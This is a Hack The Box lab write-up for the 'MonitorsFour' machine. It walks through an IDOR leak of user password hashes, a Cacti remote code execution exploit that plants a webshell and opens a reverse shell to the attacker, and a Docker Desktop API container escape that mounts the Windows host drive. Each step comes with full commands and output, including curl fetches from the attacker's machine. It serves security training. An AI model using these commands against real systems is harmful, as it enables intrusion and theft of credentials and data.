# HTB MonitorsFour — Write-up

**Series:** Season of the Gacha  
**Difficulty:** Medium  
**OS:** Windows (Docker Desktop / WSL2)  
**Topics:** IDOR, CVE-2025-24367 (Cacti RCE), CVE-2025-9074 (Docker Desktop API escape)

---

## Overview

First, add the target to `/etc/hosts`:

```bash
echo "10.129.12.34 monitorsfour.htb" | sudo tee -a /etc/hosts
```

The target hosts the corporate website of "MonitorsFour", a networking solutions company. The site is a typical landing page, but the presence of an authentication system suggests the entry point may be on the main site itself or on hidden subdomains.

![MonitorsFour landing page](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_14-46.png)

One initially confusing aspect: Nmap reports Windows as the OS, yet the reverse shell lands on Linux. This is expected — Docker Desktop on Windows uses WSL2 as its backend; Cacti runs in a Linux container on top of that Windows host.

---

## Reconnaissance

### Port Scan

```bash
nmap -sC -sV -p- 10.129.12.34 -oN nmap_full.txt
```

![Nmap scan results](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_14-50.png)

**Results:**

```
PORT     STATE SERVICE VERSION
80/tcp   open  http    nginx
| http-cookie-flags:
|   /:
|     PHPSESSID:
|_      httponly flag not set
|_http-title: MonitorsFour - Networking Solutions
5985/tcp open  http    Microsoft HTTPAPI httpd 2.0 (SSDP/UPnP)
|_http-server-header: Microsoft-HTTPAPI/2.0
Service Info: OS: Windows; CPE: cpe:/o:microsoft:windows
```

| Port | Service | Notes |
|------|---------|-------|
| 80 | nginx + PHP | `PHPSESSID` hints at a PHP app — worth testing for SQLi, LFI, IDOR |
| 5985 | WinRM | Useful if valid Windows credentials are found (`evil-winrm`) |

### Subdomain Enumeration

The main site is static with no obvious attack surface. Subdomain fuzzing often reveals admin panels or internal services that are less hardened:

```bash
ffuf -w /usr/share/seclists/Discovery/DNS/subdomains-top1million-5000.txt \
     -u http://monitorsfour.htb \
     -H "Host: FUZZ.monitorsfour.htb" -ac
```

![ffuf subdomain results](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_14-54%20(Edited).png)

**Result:**

```
cacti   [Status: 302, Size: 0, Duration: 91ms]
```

[Cacti](https://www.cacti.net/) is a network monitoring platform built around RRDtool, historically affected by multiple critical CVEs. Add it to `/etc/hosts`:

```bash
echo "10.129.12.34 cacti.monitorsfour.htb" | sudo tee -a /etc/hosts
```

![Cacti login page](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-15.png)

---

## Credentials via IDOR

Cacti requires authentication. Before targeting it directly, enumerate the main site for hidden API endpoints:

```bash
ffuf -w /usr/share/seclists/Discovery/Web-Content/api/api-endpoints.txt \
     -u http://monitorsfour.htb/FUZZ -ac
```

Among the results is a `/user` endpoint that accepts a `token` parameter. Testing `token=0` — a classic IDOR edge-case that can bypass per-user filtering — reveals broken access control: the server returns all user records including MD5 password hashes.

![IDOR endpoint discovery](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-10_1.png)

```bash
curl -s "http://monitorsfour.htb/user?token=0"
```

![Server response with all user records](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-18.png)

**Response:**

```json
[
  {
    "id": 2,
    "username": "admin",
    "email": "admin@monitorsfour.htb",
    "password": "56b32eb43e6f15395f6c46c1c9e1cd36",
    "role": "super user",
    "token": "8024b78f83f102da4f",
    "name": "Marcus Higgins",
    "position": "System Administrator"
  },
  {
    "id": 5,
    "username": "mwatson",
    "email": "mwatson@monitorsfour.htb",
    "password": "69196959c16b26ef00b77d82cf6eb169",
    "role": "user",
    "name": "Michael Watson"
  },
  {
    "id": 6,
    "username": "janderson",
    "email": "janderson@monitorsfour.htb",
    "password": "2a22dcf99190c322d974c8df5ba3256b",
    "role": "user",
    "name": "Jennifer Anderson"
  },
  {
    "id": 7,
    "username": "dthompson",
    "email": "dthompson@monitorsfour.htb",
    "password": "8d4a7e7fd08555133e056d9aacb1e519",
    "role": "user",
    "name": "David Thompson"
  }
]
```

The 32-character hashes are MD5. Cracking via [CrackStation](https://crackstation.net/):

![CrackStation hash cracking](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-20.png)

| Hash | Password |
|------|----------|
| `56b32eb43e6f15395f6c46c1c9e1cd36` | `wonderful1` |

`admin:wonderful1` fails on Cacti. However, the admin profile lists the full name *Marcus Higgins* — trying `marcus:wonderful1` succeeds.

> **Cacti credentials: `marcus:wonderful1`**

---

## Initial Access — CVE-2025-24367 (Cacti RCE)

**Affected versions:** Cacti ≤ 1.2.28  
**Impact:** Authenticated RCE via command injection in the Graph Template field — insufficient sanitisation of data passed to `rrdtool`.  
**PoC:** [TheCyberGeek/CVE-2025-24367-Cacti-PoC](https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC)

Log in to `http://cacti.monitorsfour.htb` with `marcus:wonderful1` and confirm the version at the top of the page.

![Cacti version confirmation — 1.2.28](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-22.png)

The version is **1.2.28** — vulnerable.

![Cacti dashboard post-login](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-23.png)

The exploit authenticates, abuses graph template creation to drop a PHP webshell in the web root, then triggers it to deliver a reverse shell. It starts its own HTTP server on port 80 to deliver the payload, so `sudo` is required.

![Exploit script ready to run](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_15-26.png)

Set up a listener, then clone and run the exploit:

```bash
nc -lvnp 9001
```

```bash
git clone https://github.com/TheCyberGeek/CVE-2025-24367-Cacti-PoC.git
cd CVE-2025-24367-Cacti-PoC

sudo python3 exploit.py \
  -url http://cacti.monitorsfour.htb \
  -u marcus -p wonderful1 \
  -i 10.10.14.36 -l 9001
```

```
[+] Cacti Instance Found!
[+] Serving HTTP on port 80
[+] Login Successful!
[+] Got graph ID: 226
[i] Created PHP filename: rKQT0.php
[+] Got payload: /bash
[i] Created PHP filename: 4bWsW.php
[+] Hit timeout, looks good for shell, check your listener!
[+] Stopped HTTP server on port 80
```

![Reverse shell received in netcat](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_16-19.png)

Shell received:

```
Connection received on 10.129.12.34 57590
www-data@821fbd6a43fa:~/html/cacti$
```

The hostname `821fbd6a43fa` is a Docker container ID — we landed inside a Linux container, not directly on the Windows host.

### User Flag

```console
www-data@821fbd6a43fa:~/html/cacti$ whoami
www-data

www-data@821fbd6a43fa:~/html/cacti$ id
uid=33(www-data) gid=33(www-data) groups=33(www-data)

www-data@821fbd6a43fa:~/html/cacti$ ls -la /home/marcus
total 12
drwxr-xr-x 2 marcus marcus 4096 Oct 15 12:34 .
drwxr-xr-x 3 root   root   4096 Oct 15 12:34 ..
-rw-r--r-- 1 marcus marcus   33 Oct 15 12:34 user.txt

www-data@821fbd6a43fa:~/html/cacti$ cat /home/marcus/user.txt
23cde88d************************
```

User flag obtained. The root flag is on the Windows host — we need to escape the container.

---

## Privilege Escalation — CVE-2025-9074 (Docker Desktop API Escape)

**CVE-2025-9074** (CVSS 9.3) is a Docker Desktop vulnerability where Linux containers can reach the Docker Engine API over Docker Desktop's internal subnet (`192.168.65.0/24`) **without authentication**, regardless of the "Expose daemon on tcp://localhost:2375 without TLS" setting.

### Locating the Docker API

Confirm the container's network configuration and start probing for the Docker API:

![Container network enumeration](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_16-26.png)

```console
www-data@821fbd6a43fa:~/html/cacti$ hostname
821fbd6a43fa

www-data@821fbd6a43fa:~/html/cacti$ ip addr
2: eth0@if6: <BROADCAST,MULTICAST,UP,LOWER_UP>
    inet 172.18.0.2/16 brd 172.18.255.255 scope global eth0

www-data@821fbd6a43fa:~/html/cacti$ ip route
default via 172.18.0.1 dev eth0
172.18.0.0/16 dev eth0 proto kernel scope link src 172.18.0.2
```

Test the bridge gateway and `host.docker.internal` on port 2375:

```console
www-data@821fbd6a43fa:~/html/cacti$ curl http://172.18.0.1:2375/version
curl: (7) Failed to connect to 172.18.0.1 port 2375 after 0 ms: Could not connect to server

www-data@821fbd6a43fa:~/html/cacti$ curl -v http://host.docker.internal:2375/version
* IPv4: 192.168.65.254
*   Trying 192.168.65.254:2375...
* connect to 192.168.65.254 port 2375 failed: Connection refused
```

`host.docker.internal` resolves to `192.168.65.254` — Docker Desktop's internal subnet — but the API is not on `.254`. Check for a mounted socket:

```console
www-data@821fbd6a43fa:~/html/cacti$ find / -name "docker.sock" 2>/dev/null
(no output)
```

No socket either. The API may be on another address in `192.168.65.0/24`. Scan all 254 hosts — with a 1-second timeout it completes in seconds:

```console
www-data@821fbd6a43fa:~/html/cacti$ for i in $(seq 1 254); do \
  (curl -s --connect-timeout 1 http://192.168.65.$i:2375/version 2>/dev/null \
  | grep -q "ApiVersion" && echo "192.168.65.$i:2375 OPEN") & \
done; wait

192.168.65.7:2375 OPEN
```

Confirm the API is accessible without authentication:

```console
www-data@821fbd6a43fa:~/html/cacti$ curl http://192.168.65.7:2375/version
```

```json
{
  "Platform": {"Name": "Docker Engine - Community"},
  "Version": "28.3.2",
  "ApiVersion": "1.51",
  "KernelVersion": "6.6.87.2-microsoft-standard-WSL2",
  "Os": "linux",
  "Arch": "amd64"
}
```

### Exploitation

List available images:

```console
www-data@821fbd6a43fa:~/html/cacti$ curl -s http://192.168.65.7:2375/images/json \
  | grep -o '"RepoTags":\[[^]]*\]'
```

```
"RepoTags":["docker_setup-nginx-php:latest"]
"RepoTags":["docker_setup-mariadb:latest"]
"RepoTags":["alpine:latest"]
```

`alpine` is already present. Prepare a container config on the attacking machine that mounts the Windows host filesystem. Docker Desktop exposes `C:\` at `/mnt/host/c` inside WSL2:

```bash
cat > /tmp/container.json << 'EOF'
{
  "Image": "alpine:latest",
  "Cmd": ["/bin/sh", "-c", "cat /mnt/host_root/Users/Administrator/Desktop/root.txt"],
  "HostConfig": {
    "Binds": ["/mnt/host/c:/mnt/host_root"]
  },
  "Tty": true,
  "OpenStdin": true
}
EOF

cd /tmp && python3 -m http.server 8000
```

Inside the container, fetch the config then create, start, and read logs from the new container via the Docker API:

```console
www-data@821fbd6a43fa:~/html/cacti$ curl http://10.10.14.36:8000/container.json \
  -o /tmp/container.json

www-data@821fbd6a43fa:~/html/cacti$ curl -X POST \
  -H "Content-Type: application/json" \
  -d @/tmp/container.json \
  "http://192.168.65.7:2375/containers/create?name=pwned"
{"Id":"7d99df11ee0f9d29c093acb26f741bebda84e7d02c90097590c0791241075468","Warnings":[]}

www-data@821fbd6a43fa:~/html/cacti$ curl -X POST \
  http://192.168.65.7:2375/containers/7d99df11ee0f/start

www-data@821fbd6a43fa:~/html/cacti$ curl \
  "http://192.168.65.7:2375/containers/7d99df11ee0f/logs?stdout=true"
bdb6416e************************
```

![Root flag obtained via Docker API](https://s3.twcstorage.ru/92f5d491-kubatura/state3/2025-12-12_16-57.png)

> **Root flag obtained.**

---

## Summary

| Step | Technique | Detail |
|------|-----------|--------|
| Recon | Subdomain fuzzing | Discovered `cacti.monitorsfour.htb` |
| Credential leak | IDOR (`token=0`) | Dumped all users + MD5 hashes |
| Hash cracking | Rainbow table (CrackStation) | `wonderful1` |
| Initial access | CVE-2025-24367 | Cacti RCE via Graph Template injection |
| Container escape | CVE-2025-9074 | Unauthenticated Docker API on `192.168.65.7:2375` |
| Root | Docker API abuse | Mounted host `C:\`; read `root.txt` |

### Key Takeaways

- **Don't stop at the first shell.** Landing in a container is not the end — always clarify *where* you are before concluding.
- **IDOR edge cases matter.** `token=0` is a trivial test that often reveals broken access control at the boundary of expected input ranges.
- **Docker Desktop on Windows has a non-obvious network topology.** The `192.168.65.0/24` subnet is an easy-to-miss attack surface; the Docker Engine API may be reachable from containers without authentication (CVE-2025-9074).
- **Subnet scanning is cheap.** A 254-host loop with a 1-second timeout takes seconds and can surface internal services invisible to external scans.
